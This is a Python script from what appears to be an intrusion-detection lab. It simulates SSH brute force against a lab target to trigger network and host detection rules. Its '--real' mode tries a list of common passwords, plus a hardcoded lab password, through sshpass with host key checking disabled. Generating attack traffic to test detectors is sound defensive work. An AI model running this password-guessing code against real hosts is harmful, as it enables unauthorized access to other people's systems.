"""
attacks/brute_force.py — force brute SSH simulée (tentatives de connexion).
Usage : python -m attacks.brute_force 192.168.56.20 22
Ouvre de nombreuses connexions vers le port SSH -> SID-1004 (NIDS, comptage de
connexions). N'authentifie pas réellement : la répétition de connexions
suffit à déclencher la détection réseau. Fonctionne contre n'importe quel
port de config.yaml: nids.signatures.brute_force.ports (22/21/23/3389/3306/445).

Pour déclencher aussi SID-3002/SID-3003 (HIDS, /var/log/auth.log — nécessite
de VRAIES tentatives SSH), utilise --real : essaie plusieurs mots de passe
via sshpass+ssh contre l'utilisateur 'test' (créé par défaut sur les cibles,
mot de passe réel 'test123' tenté en dernier pour démontrer aussi la
corrélation "connexion réussie après une série d'échecs").
"""
import shutil
import socket
import subprocess
import sys
import time

WRONG_PASSWORDS = ["azerty", "123456", "letmein", "admin", "qwerty", "password1"]
REAL_PASSWORD = "test123"           # cf. docker/Dockerfile.target (utilisateur 'test')


def brute(target, port, attempts=25):
    print(f"[brute] {attempts} tentatives sur {target}:{port}")
    for i in range(attempts):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((target, port))
            s.send(b"SSH-2.0-BruteBot\r\n")
            s.close()
        except Exception:
            pass
        time.sleep(0.2)
    print("[brute] terminé")


def brute_real_ssh(target, user="test", port=22, passwords=None,
                    finish_with_real_password=True):
    """Tentatives SSH authentiques (sshpass+ssh) -> alimente /var/log/auth.log
    sur la cible (SID-3002), puis une connexion réussie (SID-3003)."""
    if not shutil.which("sshpass") or not shutil.which("ssh"):
        print("[brute-ssh] sshpass/ssh introuvables (installés dans "
              "docker/Dockerfile.attacker) -> impossible en mode --real")
        return
    passwords = list(passwords or WRONG_PASSWORDS)
    if finish_with_real_password:
        passwords.append(REAL_PASSWORD)
    print(f"[brute-ssh] {len(passwords)} tentatives SSH réelles sur "
          f"{user}@{target}:{port}")
    for pw in passwords:
        ok = subprocess.run(
            ["sshpass", "-p", pw, "ssh",
             "-o", "StrictHostKeyChecking=no",
             "-o", "UserKnownHostsFile=/dev/null",
             "-o", "ConnectTimeout=3",
             "-o", "LogLevel=ERROR",
             "-p", str(port), f"{user}@{target}", "exit"],
            capture_output=True)
        status = "RÉUSSI" if ok.returncode == 0 else "échec"
        print(f"[brute-ssh]   mot de passe '{pw}' -> {status}")
        time.sleep(0.3)
    print("[brute-ssh] terminé")


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.20"
    if "--real" in sys.argv:
        brute_real_ssh(target)
    else:
        port = int(sys.argv[2]) if len(sys.argv) > 2 else 22
        brute(target, port)
